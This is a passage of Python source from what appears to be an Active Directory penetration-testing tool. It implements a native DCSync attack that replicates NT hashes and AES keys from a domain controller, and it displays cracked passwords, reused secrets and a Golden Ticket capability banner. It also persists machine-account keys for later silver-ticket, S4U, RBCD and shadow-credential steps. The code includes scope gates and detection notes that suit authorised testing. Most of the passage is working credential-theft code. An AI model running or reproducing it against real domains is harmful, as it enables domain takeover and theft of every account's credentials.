    cracked_reused_accounts = sum(len(rows) for rows in cracked_reuse_groups.values())
    uncracked_reused_accounts = sum(
        len(rows) for rows in uncracked_reuse_groups.values()
    )

    total = len(cracked_rows) + len(uncracked_rows)

    # Persist the SAME block the panel just gated on, so the client deliverable
    # and the web CTEM read the operator's numbers rather than deriving their own.
    _record_password_hygiene(shell, domain, hygiene)

    _capture_dcsync_batch_cracking_summary_telemetry(
        shell,
        domain=domain,
        total=total,
        cracked_total=cracked_total,
        uncracked_total=uncracked_total,
        tier0_extracted=tier0_extracted,
        tier0_cracked=tier0_cracked,
        high_value_extracted=high_value_extracted,
        high_value_cracked=high_value_cracked,
        extracted_by_tier=extracted_by_segment,
        cracked_by_tier=cracked_by_segment,
        cracked_reuse_groups=cracked_reuse_groups,
        uncracked_reuse_groups=uncracked_reuse_groups,
    )

    marked_domain = mark_sensitive(domain, "domain")

    # ------------------------------------------------------------------
    # Visual crack-rate progress bar (ASCII, always visible)
    # ------------------------------------------------------------------
    BAR_WIDTH = 40
    filled = round((cracked_total / total) * BAR_WIDTH) if total > 0 else 0
    unfilled = BAR_WIDTH - filled
    crack_pct = (cracked_total / total * 100) if total > 0 else 0.0
    bar_text = _RichText()
    bar_text.append("  [", style=MUTED)
    bar_text.append("█" * filled, style=f"bold {ACID_GREEN}")
    bar_text.append("░" * unfilled, style=GHOST)
    bar_text.append("]", style=MUTED)
    bar_text.append(f"  {cracked_total}/{total} cracked", style=f"bold {ACID_GREEN}")
    bar_text.append(f"  ({crack_pct:.1f}%)", style=MUTED)

    # ------------------------------------------------------------------
    # Tier breakdown rows
    # ------------------------------------------------------------------
    def _tier_summary_line(
        label: str,
        label_style: str,
        cracked: int,
        extracted: int,
    ) -> _RichText:
        line = _RichText()
        # The bar is narrower than it was because the label beside it is now the
        # canonical tier wording, which is longer than the three words it
        # replaced. The wording is the SSOT's and is never abbreviated here.
        width = 14
        seg_filled = round((cracked / extracted) * width) if extracted > 0 else 0
        seg_bar = "█" * seg_filled + "░" * (width - seg_filled)
        crack_rate = f"{(cracked / extracted * 100):.0f}%" if extracted > 0 else "—"
        line.append(f"  {label:<38}", style=label_style)
        line.append(f"  {cracked}/{extracted}", style=f"bold {label_style}")
        line.append(f"  [{seg_bar}]", style=MUTED)
        line.append(f"  {crack_rate}", style=label_style)
        return line

    # One line per tier that HAS accounts, worst first, labelled by the ONE
    # owner of the tier wording. A tier with nothing in it is not drawn: a row
    # reading "0/0 —" is what the removed high-value bucket contributed.
    _TIER_LINE_STYLES = {
        TIER_TOKEN_TIER0_DIRECT: LAVA,
        TIER_TOKEN_TIER0_ESCALATION_CAPABLE: AMBER,
        TIER_TOKEN_TIER1: ICE_BLUE,
        TIER_TOKEN_TIER2: MUTED,
        TIER_TOKEN_UNGRADED: GHOST,
    }
    tier_lines = [
        _tier_summary_line(
            str(segment.get("label") or segment.get("tier") or ""),
            _TIER_LINE_STYLES.get(str(segment.get("tier") or ""), MUTED),
            int(segment.get("recovered") or 0),
            int(segment.get("extracted") or 0),
        )
        for segment in hygiene_segments
        if int(segment.get("extracted") or 0) > 0
    ]
    # The orthogonal axis gets its own line, below the tiers and visibly apart,
    # because a high-value account is already counted in its tier above.
    if high_value_extracted > 0:
        tier_lines.append(
            _tier_summary_line(
                "High-value (any tier)",
                AMBER,
                high_value_cracked,
                high_value_extracted,
            )
        )

    # ------------------------------------------------------------------
    # CRACKED / UNCRACKED / REUSED section headers
    # ------------------------------------------------------------------
    cracked_header = _RichText()
    cracked_header.append(" ● CRACKED ", style=f"bold white on {ACID_GREEN}")
    cracked_header.append(f"  {cracked_total} credentials", style=f"bold {ACID_GREEN}")

    uncracked_header = _RichText()
    uncracked_header.append(" ○ UNCRACKED ", style=f"bold white on {LAVA}")
    uncracked_header.append(f"  {uncracked_total} hashes retained", style=MUTED)

    reuse_groups_total = len(cracked_reuse_groups) + len(uncracked_reuse_groups)
    reuse_accounts_total = cracked_reused_accounts + uncracked_reused_accounts
    reused_header = _RichText()
    reused_header.append(" ↺ REUSED ", style=f"bold white on {AMBER}")
    if reuse_groups_total:
        reused_header.append(
            f"  {reuse_accounts_total} accounts across {reuse_groups_total} shared secret(s)",
            style=f"bold {AMBER}",
        )
    else:
        reused_header.append("  no reuse detected", style=MUTED)

    # ------------------------------------------------------------------
    # Top-value account line
    # ------------------------------------------------------------------
    top_value_line = _RichText()
    top_value_user: str | None = None
    top_value_style = MUTED
    if krbtgt_cracked:
        top_value_user = "krbtgt"
        top_value_style = LAVA
    else:
        # The most privileged recovered account, by tier rank. An ungraded
        # account never wins the slot: it is not evidence of privilege.
        ranked = sorted(
            (
                row
                for row in cracked_rows
                if str(row.get("privilege_tier") or "")
                in (
                    TIER_TOKEN_TIER0_DIRECT,
                    TIER_TOKEN_TIER0_ESCALATION_CAPABLE,
                    TIER_TOKEN_TIER1,
                )
            ),
            key=lambda row: privilege_tier_token_rank(row.get("privilege_tier")),
        )
        if ranked:
            top_value_user = str(ranked[0].get("raw_user") or "")
            top_value_style = (
                LAVA if token_is_tier0(ranked[0].get("privilege_tier")) else ICE_BLUE
            )

    if top_value_user:
        top_value_line.append("  Top value  ", style=MUTED)
        top_value_line.append(
            mark_sensitive(top_value_user, "user"), style=f"bold {top_value_style}"
        )

    summary_body = _RichGroup(
        _RichText(""),
        bar_text,
        _RichText(""),
        _RichText("─" * 48, style=GHOST),
        _RichText(""),
        *tier_lines,
        _RichText(""),
        _RichText("─" * 48, style=GHOST),
        _RichText(""),
        cracked_header,
        _RichText(""),
        uncracked_header,
        _RichText(""),
        reused_header,
        *((_RichText(""), top_value_line) if top_value_user else ()),
        _RichText(""),
    )
    print_panel(
        summary_body,
        title=f"[bold {ICE_BLUE}]DCSync Cracking Summary  {marked_domain}[/bold {ICE_BLUE}]",
        border_style=ICE_BLUE,
        expand=False,
    )
    if _local_recovery_in_flight(shell, domain):
        # These are the figures of the stages that ran in the scan flow. The
        # longest stage is still running; the whole picture is the scan end's.
        print_info(
            "These figures cover the quick recovery stages. The longest stage is "
            "still running in the background, and the final recovery figures are "
            "reported at the end of the scan."
        )

    # ------------------------------------------------------------------
    # Golden ticket banner — only when krbtgt was cracked
    # ------------------------------------------------------------------
    if krbtgt_cracked:
        gt_line1 = _RichText()
        gt_line1.append("  krbtgt CRACKED", style=f"bold {LAVA}")
        gt_line1.append(
            ": Golden Ticket forging is now possible", style="bold white"
        )
        gt_line2 = _RichText()
        gt_line2.append(
            "  Forge a TGT for any account, any group, any lifetime.",
            style=MUTED,
        )
        gt_line3 = _RichText()
        gt_line3.append(
            "  Rotate the krbtgt password twice on the DC to invalidate all forged tickets.",
            style=MUTED,
        )
        gt_body = _RichGroup(
            _RichText(""),
            gt_line1,
            gt_line2,
            _RichText(""),
            gt_line3,
            _RichText(""),
        )
        print_panel(
            gt_body,
            title=f"[bold white on {LAVA}] GOLDEN TICKET CAPABILITY [/bold white on {LAVA}]",
            border_style=LAVA,
            expand=False,
        )

    thresholds = _resolve_dcsync_all_ui_thresholds()
    large_threshold = thresholds["large_threshold"]
    huge_threshold = thresholds["huge_threshold"]
    cracked_preview_default = thresholds["cracked_preview_default"]
    cracked_preview_large = thresholds["cracked_preview_large"]
    uncracked_table_max = thresholds["uncracked_table_max"]

    if total >= huge_threshold:
        print_info(
            "Large environment detected. Showing aggregate results only to keep output concise."
        )
        return

    if total >= large_threshold:
        cracked_preview_limit = cracked_preview_large
    else:
        cracked_preview_limit = cracked_preview_default

    if cracked_rows:
        # One row per tier that has accounts, so the Extracted column sums to
        # the extracted total and the table reconciles. The ungraded row is a
        # real row: those accounts exist and the assessment could not place
        # them, which is a gap to close rather than a reason to call them
        # standard.
        segment_breakdown_rows = []
        for segment in hygiene_segments:
            extracted_count = int(segment.get("extracted") or 0)
            if extracted_count <= 0:
                continue
            cracked_count = int(segment.get("recovered") or 0)
            uncracked_count = max(extracted_count - cracked_count, 0)
            segment_breakdown_rows.append(
                {
                    "Privilege Tier": str(
                        segment.get("label") or segment.get("tier") or ""
                    ),
                    "Extracted": str(extracted_count),
                    "Cracked": str(cracked_count),
                    "Uncracked": str(uncracked_count),
                    "Crack Rate": _format_percent(cracked_count, extracted_count),
                    "Share of Cracked": _format_percent(cracked_count, cracked_total),
                }
            )
        print_info_table(
            segment_breakdown_rows,
            [
                "Privilege Tier",
                "Extracted",
                "Cracked",
                "Uncracked",
                "Crack Rate",
                "Share of Cracked",
            ],
            title="Cracked Privilege Breakdown",
        )
        print_info_table(
            cracked_rows[:cracked_preview_limit],
            ["User", "Password"],
            title="Cracked Credentials",
        )
        if len(cracked_rows) > cracked_preview_limit:
            print_info(
                "Showing first "
                f"{cracked_preview_limit} cracked credentials out of {len(cracked_rows)}."
            )

    if (
        uncracked_rows
        and total < large_threshold
        and len(uncracked_rows) <= uncracked_table_max
    ):
        print_info_table(
            uncracked_rows,
            ["User", "Hash"],
            title="Uncracked Hashes",
        )
    elif uncracked_rows:
        print_info(f"Uncracked hashes retained for {len(uncracked_rows)} account(s).")

    reuse_rows: list[dict[str, str]] = []

    def _append_reuse_rows(
        *,
        secret_label: str,
        groups: dict[str, list[dict[str, str]]],
    ) -> None:
        ordered = sorted(
            groups.items(),
            key=lambda item: (-len(item[1]), str(item[0]).casefold()),
        )
        for secret_value, rows in ordered[:5]:
            # The most privileged tier the cluster touches, named. Three count
            # columns said how many accounts were inside Tier 0 without saying
            # whether one of them controls the domain or is one technique away
            # from it, which is the difference between a critical finding and a
            # high one.
            top_tier = highest_privilege_tier_token(
                str(row.get("privilege_tier") or "") for row in rows
            )
            reuse_rows.append(
                {
                    "Secret Type": secret_label,
                    "Secret": mark_sensitive(str(secret_value), "password"),
                    "Accounts": str(len(rows)),
                    "Highest Tier": privilege_tier_label_for_token(top_tier)
                    or top_tier,
                }
            )

    _append_reuse_rows(secret_label="Password", groups=cracked_reuse_groups)
    _append_reuse_rows(secret_label="Hash", groups=uncracked_reuse_groups)

    if reuse_rows:
        print_info_table(
            reuse_rows,
            ["Secret Type", "Secret", "Accounts", "Highest Tier"],
            title="Top Reused Secrets",
        )


def _select_dcsync_ccache(
    explicit_ccache: str | None, workspace_ccache: str | None
) -> str | None:
    """Return the ccache DCSync should authenticate with, honouring the
    documented priority: an EXPLICIT caller-passed ccache (priority 1, e.g. a
    minted S4U service ticket handed to this call) beats a by-username workspace
    ccache found in ``kerberos_tickets`` (priority 2). An explicitly-passed
    ticket must never be silently overridden by a TGT matched only by username.
    """
    return explicit_ccache or workspace_ccache


def _persist_machine_account_kerberos_keys(
    shell: Any, *, domain: str, secret: Any
) -> Any:
    """Persist a machine account's DCSync KEY MATERIAL into ``kerberos_keys``.

    A machine account replicated by the DRSUAPI full walk (DC02$, member
    computers) is dropped from the user-credential store — its password is
    120/240 random bytes, so cracking it is pointless and it must never reach the
    interactive credential picker. But its NT/AES keys ARE reusable capability:
    the cross-org TGT-delegation step needs the trusted DC machine account's AES
    keys to decrypt the coerced AP-REQ, and S4U2Self / RBCD / silver-ticket /
    shadow-creds steps all key off a computer's machine-account key too.

    So we route the KEY MATERIAL (not a credential) through the SSOT
    ``store_kerberos_principal_material`` — which writes
    ``domains_data[domain]["kerberos_keys"][<acct>]`` (the store
    ``credential_store_service.get_kerberos_key_material`` reads) WITHOUT adding a
    ``credentials`` entry and WITHOUT feeding the batch NTLM cracker. This keeps
    "persist machine keys, never crack them" true by construction: the cracker
    only ever sees the user-credential store / ``raw_credentials``, which this
    path never touches.

    Args:
        shell: Active ``PentestShell`` (source of ``domains_data``).
        domain: Domain that owns the machine account.
        secret: The streamed ``DcsyncSecret`` for the machine account.

    Returns:
        The stored :class:`KerberosKeyMaterial`, or ``None`` when the secret
        carried no reusable NT/AES key.
    """
    from adscan_internal.cli.creds import store_kerberos_principal_material

    acct = str(getattr(secret, "username", "") or "").strip()
    if not acct:
        return None

    nt_hash = str(getattr(secret, "nt_hash", "") or "") or None
    aes256 = str(getattr(secret, "aes256_key", "") or "") or None
    aes128 = str(getattr(secret, "aes128_key", "") or "") or None
    if not nt_hash and not aes256 and not aes128:
        return None

    sid_value = getattr(secret, "sid", None)
    rid = ""
    if sid_value:
        try:
            rid = str(int(str(sid_value).rsplit("-", 1)[1]))
        except (ValueError, IndexError):
            rid = ""

    # Best-effort resolution of the machine's own host (for target_host context);
    # the machine account $ name maps to its short hostname.
    target_host = acct[:-1] if acct.endswith("$") else ""

    try:
        return store_kerberos_principal_material(
            shell,
            domain=domain,
            username=acct,
            nt_hash=nt_hash,
            aes256=aes256,
            aes128=aes128,
            source="dcsync",
            target_host=target_host,
            rid=rid,
        )
    except Exception as exc:  # noqa: BLE001 — a persist failure must not abort DCSync
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return None


def execute_dcsync_native(
    shell: Any,
    domain: str,
    auth_domain: str | None = None,
    target_users: list[str] | None = None,
) -> dict | None:
    """Execute DCSync via native DRSUAPI — streaming live display.

    Returns:
        ``None`` when the run aborted before secrets could be evaluated
        (missing context, missing PDC, transport failure). Otherwise a dict
        ``{"krbtgt": bool, "tier0_count": int, "total": int}`` summarising
        what was extracted, so callers (notably the attack-graph step
        executor) can decide whether the DCSync edge should be marked as
        ``success`` or ``failed``. An empty result additionally carries
        ``vantage_unreachable``: ``True`` when the replication port range never
        answered, so the caller states the real cause instead of blaming the
        acting principal's rights for a transport it never had.


    Streams DRSUAPI secrets via the native dump service and runs the standard
    credential persistence + post-processing pipeline.

    Args:
        shell: The active ``PentestShell`` instance.
        domain: Target domain being replicated (enumeration target).
        auth_domain: Domain the credential belongs to. Defaults to ``domain``
            when the authenticating user lives in the same domain.
        target_users: List of sAMAccountNames to replicate. ``None`` / empty
            means "all users" (full DRSUAPI walk).
    """
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_relation_runner,
    )

    # Scan policy (spec 2026-11-04 § 7.2 S6): refuse before any network I/O.
    if not gate_relation_runner(shell, "dcsync"):
        return None

    # Engagement scope: the one DRSUAPI seam every DCSync reaches (run_dcsync,
    # the RaiseChild forest-root loot, the cross-organisation delegation), so a
    # caller that skipped its own check still never replicates a domain, or
    # signs in to one, outside the scope. A read: no contact before it.
    from adscan_internal.services.engagement_scope import (  # noqa: PLC0415
        gate_cross_domain_technique,
    )

    if not gate_cross_domain_technique(
        shell,
        technique="DCSync",
        source_domain=auth_domain or domain,
        target_domain=domain,
        surface="dcsync",
        note_edge=False,
    ):
        return None

    from adscan_internal.services.async_bridge import run_async_sync
    import time

    from adscan_internal.services.exploitation.native_dump_service import (
        NativeDumpService,
    )
    from adscan_internal.services.exploitation.dump_display import (
        DumpDisplay,
        DcsyncFailure,
        classify_dcsync_failure,
        dcsync_auth_rejection_detail,
    )
    from adscan_internal.services.smb_transport import SMBConfig
    from adscan_internal.principal_utils import is_machine_account

    # ------------------------------------------------------------------ #
    # 1. Build SMBConfig from _current_dcsync_context + domains_data
    # ------------------------------------------------------------------ #
    context = getattr(shell, "_current_dcsync_context", None)
    if not isinstance(context, dict):
        print_error("execute_dcsync_native: missing DCSync context. Cannot proceed.")
        return None

    username: str = str(context.get("username") or "")
    password: str = str(context.get("password") or "")
    target_user: str = str(context.get("target_user") or "")

    domain_data = (getattr(shell, "domains_data", {}) or {}).get(domain, {})
    pdc_ip: str = str(domain_data.get("pdc") or "")
    pdc_hostname: str | None = domain_data.get("pdc_hostname") or None

    if not pdc_ip:
        print_error(
            f"execute_dcsync_native: no PDC IP for domain {mark_sensitive(domain, 'domain')}."
        )
        return None

    effective_auth_domain: str = auth_domain or domain

    # Cross-forest KDC resolution. ``pdc_ip`` is the TARGET realm's DC (the
    # replication source, keyed on ``domains_data[domain]``). The credential's own
    # AS-REQ / TGT mint MUST go to the AUTH realm's KDC — a KDC only issues an
    # AS-REP for principals in its own realm, so minting ``user@AUTH_REALM`` against
    # the target realm's KDC yields KDC_ERR_C_PRINCIPAL_UNKNOWN and the Kerberos
    # path silently degrades to NTLM (which a hardened cross-forest trust blocks).
    # ``do_dcsync`` threads a distinct ``auth_domain`` precisely so the AS-REQ hits
    # the credential's KDC; honor that here. In the single-domain case this equals
    # ``pdc_ip`` (same record), so a same-forest DCSync is unchanged.
    from adscan_internal.services.cross_forest_kdc import (
        resolve_auth_kdc_for_cross_forest,
    )

    auth_kdc_ip: str = str(
        resolve_auth_kdc_for_cross_forest(
            getattr(shell, "domains_data", None),
            auth_domain=effective_auth_domain,
            target_domain=domain,
        )
        or pdc_ip
    )

    # ------------------------------------------------------------------
    # Context panel — who, what, where (shown before the stream starts)
    # ------------------------------------------------------------------
    from adscan_internal.services.exploitation.dump_display import (
        ACID_GREEN,
        AMBER,
        GHOST,
        ICE_BLUE,
        MUTED,
    )

    _scope_label = "All accounts (DRSUAPI full walk)" if not target_users else (
        f"{len(target_users)} targeted account(s)"
    )
    _auth_label = f"{mark_sensitive(username, 'user')}@{mark_sensitive(effective_auth_domain, 'domain')}"
    _target_label = mark_sensitive(pdc_hostname or pdc_ip, "domain")

    _ctx_line1 = _RichText()
    _ctx_line1.append("  Operation    ", style=MUTED)
    _ctx_line1.append("DCSync via native DRSUAPI", style=f"bold {ICE_BLUE}")

    _ctx_line2 = _RichText()
    _ctx_line2.append("  Credential   ", style=MUTED)
    _ctx_line2.append(_auth_label, style=f"bold {ACID_GREEN}")

    _ctx_line3 = _RichText()
    _ctx_line3.append("  Target DC    ", style=MUTED)
    _ctx_line3.append(_target_label, style=f"bold {ICE_BLUE}")
    if pdc_ip and pdc_hostname and pdc_ip != pdc_hostname:
        _ctx_line3.append(f"  ({pdc_ip})", style=MUTED)

    _ctx_line4 = _RichText()
    _ctx_line4.append("  Scope        ", style=MUTED)
    _ctx_line4.append(_scope_label, style=MUTED)

    _ctx_opsec = _RichText()
    _ctx_opsec.append("  Detection    ", style=MUTED)
    _ctx_opsec.append(
        "MDI Event 4662, high severity. Source IP visible in DC security log.",
        style=f"bold {AMBER}",
    )

    _ctx_body = _RichGroup(
        _RichText(""),
        _ctx_line1,
        _ctx_line2,
        _ctx_line3,
        _ctx_line4,
        _RichText(""),
        _RichText("─" * 48, style=GHOST),
        _RichText(""),
        _ctx_opsec,
        _RichText(""),
    )
    print_panel(
        _ctx_body,
        title=f"[bold {ICE_BLUE}]Initiating DCSync[/bold {ICE_BLUE}]",
        border_style=ICE_BLUE,
        expand=False,
    )

    is_hash = len(password) == 32 and all(
        c in "0123456789abcdef" for c in password.lower()
    )
    is_ccache = password.lower().endswith(".ccache")

    # Always use an explicit ccache for DCSync — never rely on KRB5CCNAME or
    # plaintext NTLM.  bind_workspace_ticket_for_user() (called by the LDAP
    # adminCount check just before) mutates KRB5CCNAME to the adscan service
    # account.  If the DCERPC auth layer (from_smb_gssapi) later picks up the
    # contaminated global cache it authenticates as the wrong user, causing
    # ERROR_DS_DRA_BAD_DN on DRSGetNCChanges.  Passing ccache_path explicitly
    # forces smb+kerberos-ccache, which reads the path directly and is immune
    # to KRB5CCNAME global state.
    #
    # Priority:
    #   1. Explicit ccache in password field
    #   2. Workspace ccache already on disk for this user (NT hash or password)
    #   3. TGT minted via ensure_user_ccache (password or NT hash)
    #   4. Password / NT hash with NTLM (last resort, only if the mint fails)
    _workspace_ccache: str | None = None
    _tickets: dict = (domain_data.get("kerberos_tickets") or {})
    for _ukey, _upath in _tickets.items():
        if isinstance(_ukey, str) and _ukey.casefold() == username.casefold():
            _candidate = str(_upath or "").strip()
            if _candidate and os.path.exists(_candidate):
                _workspace_ccache = _candidate
                print_info_debug(
                    f"dcsync-native: found workspace ccache for "
                    f"{mark_sensitive(username, 'user')}: "
                    f"{mark_sensitive(_candidate, 'path')}"
                )
            break

    # For a password or NT hash: mint a TGT for THIS principal through the
    # ``ensure_user_ccache`` SSOT and bind with it as the explicit ccache, so the
    # DCERPC auth layer never touches KRB5CCNAME and a domain that refuses NTLM
    # still replicates. The SSOT writes the canonical per-user ticket in the
    # workspace (owner-only, sealed on the appliance). Only when no TGT can be
    # minted does the bind keep the secret for NTLM.
    if not is_ccache and not _workspace_ccache:
        from adscan_internal.services.kerberos_ticket_service import (
            ensure_user_ccache,
        )

        _mint_errors: list = []
        _minted = ensure_user_ccache(
            shell,
            user=username,
            domain=effective_auth_domain,
            credential=password,
            dc_ip=auth_kdc_ip,
            error_out=_mint_errors,
        )
        if _minted:
            _workspace_ccache = _minted
            print_info_debug(
                f"dcsync-native: minted TGT for "
                f"{mark_sensitive(username, 'user')} → using explicit ccache"
            )
        else:
            print_info_debug(
                f"dcsync-native: TGT mint failed for "
                f"{mark_sensitive(username, 'user')} "
                f"({'; '.join(str(e) for e in _mint_errors) or 'no reason given'}); "
                "falling back to NTLM with the supplied secret"
            )

    _krb5ccname_at_dcsync = os.environ.get("KRB5CCNAME", "<unset>")
    print_info_debug(
        f"dcsync-native: KRB5CCNAME at DCSync entry: "
        f"{mark_sensitive(_krb5ccname_at_dcsync, 'path')} | "
        f"workspace_ccache={'yes' if _workspace_ccache else 'no'} | "
        f"is_hash={is_hash} is_ccache={is_ccache}"
    )

    _explicit_ccache = password if is_ccache else None
    _use_ccache = _select_dcsync_ccache(_explicit_ccache, _workspace_ccache)

    # Keep the supplied secret in the config ALONGSIDE the minted ccache. The
    # bind stays Kerberos-first (``use_kerberos`` + ``ccache_path`` win slot 1 in
    # ``_build_smb_url`` — the password is inert for the Kerberos auth and never
    # reaches KRB5CCNAME). What the secret backs is the NTLM fallback that
    # ``smb_machine_with_fallback`` runs when the Kerberos DRSUAPI bind fails on an
    # infrastructure/soft Kerberos error (SPN/FQDN unresolved, principal unknown,
    # AP-REQ refused, ticket expired) — exactly the failures NTLM can still carry
    # with the same credential. The fallback is posture-gated (never fires when
    # NTLM is known disabled, via ``posture_snapshot`` below → ``ntlm_fallback_allowed``),
    # runs once, and goes through the sign-in seam so the lockout guard sees it.
    # Only an explicit ``.ccache`` input (ticket-only) has no secret to fall back
    # to. Without this, a Kerberos-only bind failure would make DCSync fail where
    # the pre-Kerberos NTLM path used to succeed.
    _ntlm_password = None if (is_hash or is_ccache) else (password or None)
    _ntlm_nt_hash = password if is_hash else None

    from adscan_internal.services.domain_posture import get_posture  # noqa: PLC0415

    _posture = get_posture(getattr(shell, "domains_data", {}) or {}, domain=domain)

    smb_config = SMBConfig(
        target_ip=pdc_ip,
        target_hostname=pdc_hostname,
        domain=domain,
        auth_domain=effective_auth_domain,
        username=username,
        password=_ntlm_password,
        nt_hash=_ntlm_nt_hash,
        ccache_path=_use_ccache,
        use_kerberos=bool(_use_ccache),
        posture_snapshot=_posture,
        # kdc_ip = the AUTH realm's KDC (AS stage); target_kdc_ip = the TARGET
        # realm's KDC (the referral, = the replication DC). When the realms
        # coincide (single-domain) both are pdc_ip and the bind is unchanged.
        kdc_ip=auth_kdc_ip,
        target_kdc_ip=pdc_ip,
    )
    print_info_debug(
        f"dcsync-native: SMBConfig: use_kerberos={smb_config.use_kerberos} "
        f"has_hash={bool(smb_config.nt_hash)} has_ccache={bool(smb_config.ccache_path)} "
        f"target={smb_config.target_ip} hostname={smb_config.target_hostname}"
    )

    # ------------------------------------------------------------------ #
    # 2. Stream DRSUAPI secrets via NativeDumpService.dcsync()
    # ------------------------------------------------------------------ #
    display = DumpDisplay()
    marked_domain = mark_sensitive(domain, "domain")
    display.operation_header("DCSync (native DRSUAPI)", pdc_hostname or pdc_ip, 1)
    display.phase_start(1, 1, f"Replicating secrets from {marked_domain}")
    display.start_credential_stream(f"NTDS · {marked_domain}")

    raw_credentials: List[Tuple[str, str]] = []
    raw_secrets_for_meta: list = []  # full DcsyncSecret objects — needed later for AES persistence
    aes_credentials: dict[str, str] = {}  # acct → aes256_key
    rid_by_account: dict[str, int] = {}  # acct (lowercased) → RID parsed from SID
    sid_by_account: dict[str, str] = {}  # acct (lowercased) → SID (DCSync inventory)
    enabled_by_account: dict[
        str, bool
    ] = {}  # acct (lowercased) → is_enabled (UAC bit 0x0002 inverted)
    privileged_accounts: set[str] = set()
    krbtgt_found: bool = False
    machine_accounts_shown: int = 0  # computer accounts whose key material was extracted + streamed
    builtin_admin_account: str | None = None  # populated when RID==500 row arrives
    errors_seen: int = 0
    _stream_error_types: list[str] = []  # track error class names to distinguish timeout vs access denied
    _stream_error_texts: list[str] = []  # full error strings — classify the terminal replication cause
    start_time = time.monotonic()

    def _extract_rid(sid: str | None) -> int | None:
        """Return the trailing RID component of ``sid`` or ``None``.

        Universal across locales (es-ES "Administrador", de-DE "Administrator",
        renamed builtin admins) — RID 500 / 502 are stable.
        """
        if not sid:
            return None
        try:
            return int(str(sid).rsplit("-", 1)[1])
        except (ValueError, IndexError):
            return None

    _PRIVILEGED_PREFIXES = ("administrator", "admin", "krbtgt")
    _PRIVILEGED_SUFFIXES = ("-admin", "_admin", "adm")

    def _is_privileged(acct: str) -> bool:
        low = acct.lower()
        return any(low.startswith(p) for p in _PRIVILEGED_PREFIXES) or any(
            low.endswith(s) for s in _PRIVILEGED_SUFFIXES
        )

    async def _collect() -> None:
        nonlocal errors_seen, krbtgt_found, builtin_admin_account, machine_accounts_shown
        svc = NativeDumpService()
        print_info_debug(
            f"dcsync-native: config: target={smb_config.target_ip} "
            f"domain={mark_sensitive(smb_config.domain, 'domain')} "
            f"auth_domain={mark_sensitive(smb_config.auth_domain, 'domain')} "
            f"user={mark_sensitive(smb_config.username, 'user')} "
            f"has_hash={bool(smb_config.nt_hash)} has_pass={bool(smb_config.password)} "
            f"use_kerberos={smb_config.use_kerberos} kdc={smb_config.kdc_ip}"
        )
        async for secret, err in svc.dcsync(
            smb_config,
            target_domain=domain,
            target_users=target_users or [],
        ):
            if err is not None:
                errors_seen += 1
                _stream_error_types.append(type(err).__name__)
                _stream_error_texts.append(str(err))
                print_info_debug(
                    f"dcsync-native: stream error: {type(err).__name__}: {err}"
                )
                continue
            if secret is None:
                continue

            acct = str(secret.username or "")
            nt = str(secret.nt_hash or "")

            # Machine accounts: persist the KEY MATERIAL (reusable for cross-org
            # TGT delegation / S4U2Self / RBCD / silver / shadow-creds against a
            # computer) into ``kerberos_keys``, then skip the rest of the loop —
            # so they never enter the user-credential store OR the batch NTLM
            # cracker (their passwords are 120/240 random bytes). ALL machine
            # accounts, not just DCs: the DRSUAPI walk returns them at no cost and
            # any of them can key an S4U/RBCD/shadow-creds step.
            if is_machine_account(acct):
                _persist_machine_account_kerberos_keys(
                    shell, domain=domain, secret=secret
                )
                # Show it in the live NTDS table in its own demoted [MACHINE]
                # tier so the operator SEES that ADscan extracted the computer
                # accounts (DC02$, member computers) — their key material is
                # reusable for silver-ticket / S4U2Self / RBCD / shadow-creds.
                # It is deliberately NOT appended to raw_credentials, so it never
                # enters the user-credential store, the login total, or the batch
                # NTLM cracker (its password is 120/240 random bytes).
                machine_accounts_shown += 1
                _machine_nt = str(secret.nt_hash or "")
                _machine_aes = str(secret.aes256_key or "")
                if _machine_nt or _machine_aes:
                    display.stream_dcsync_credential(
                        account=acct,
                        nt_hash=_machine_nt,
                        aes256=_machine_aes or None,
                        is_machine_account=True,
                    )
                continue
            if (
                acct.startswith("MSOL_")
                or acct.startswith("SM_")
                or acct.startswith("HealthMailbox")
            ):
                continue
            if acct.lower() in ("guest", "invitado", "defaultaccount"):
                continue

            if not nt:
                continue

            # Track AES256 keys — high value for pass-the-key when RC4 disabled
            aes256 = str(secret.aes256_key or "")
            if aes256:
                aes_credentials[acct] = aes256

            sid_value = getattr(secret, "sid", None)
            rid = _extract_rid(sid_value)
            if rid is not None:
                rid_by_account[acct.lower()] = rid
            if sid_value:
                sid_by_account[acct.lower()] = str(sid_value)
            try:
                enabled_by_account[acct.lower()] = bool(
                    getattr(secret, "is_enabled", True)
                )
            except Exception:
                enabled_by_account[acct.lower()] = True

            # RID-based detection — locale-agnostic.
            is_krbtgt = rid == 502 or acct.lower() == "krbtgt"
            if is_krbtgt:
                krbtgt_found = True
            if rid == 500 and builtin_admin_account is None:
                builtin_admin_account = acct
            is_priv = is_krbtgt or rid in (500, 512, 518, 519) or _is_privileged(acct)
            if is_priv:
                privileged_accounts.add(acct)

            raw_credentials.append((acct, nt))
            raw_secrets_for_meta.append(secret)
            display.stream_dcsync_credential(
                account=acct,
                nt_hash=nt,
                aes256=aes256 or None,
                is_krbtgt=is_krbtgt,
                is_privileged=is_priv,
                count=len(raw_credentials),
            )

    try:
        run_async_sync(_collect())
    except Exception as exc:
        telemetry.capture_exception(exc)
        display.stop_credential_stream()

        # Map known DCERPC / SMB error strings to a human-readable cause so
        # the operator understands what to fix without reading raw exception text.
        _exc_str = str(exc).lower()
        if "access_denied" in _exc_str or "access denied" in _exc_str:
            _cause = (
                f"DRSUAPI access denied. Verify DCSync rights for "
                f"{mark_sensitive(username, 'user')} on {mark_sensitive(domain, 'domain')}."
            )
        elif "logon_failure" in _exc_str or "invalid credentials" in _exc_str:
            _cause = (
                f"Authentication failed. Check credential for "
                f"{mark_sensitive(username, 'user')} (hash expired or password changed?)."
            )
        elif "bad_network_name" in _exc_str or "connection refused" in _exc_str:
            _cause = (
                f"Cannot reach PDC {mark_sensitive(pdc_hostname or pdc_ip, 'domain')}. "
                "Verify network connectivity and DC availability."
            )
        elif "kerberos" in _exc_str or "krb" in _exc_str:
            _cause = (
                "Kerberos authentication error. Check clock skew, realm, and SPN. "
                "Run with --debug for the full KRB error code."
            )
        else:
            _cause = f"Transport error ({type(exc).__name__})"

        print_error(f"DCSync failed: {_cause}")
        print_exception(show_locals=False, exception=exc)
        # A refused sign-in is a known cause, not "the replication did not run
        # for a transport reason": hand it to the calling step in the same shape
        # the stream-error path uses, so the step records what the domain
        # controller actually answered.
        from adscan_internal.services.auth_error_classification import (  # noqa: PLC0415
            exception_chain_text,
        )

        _raised_texts = [exception_chain_text(exc)]
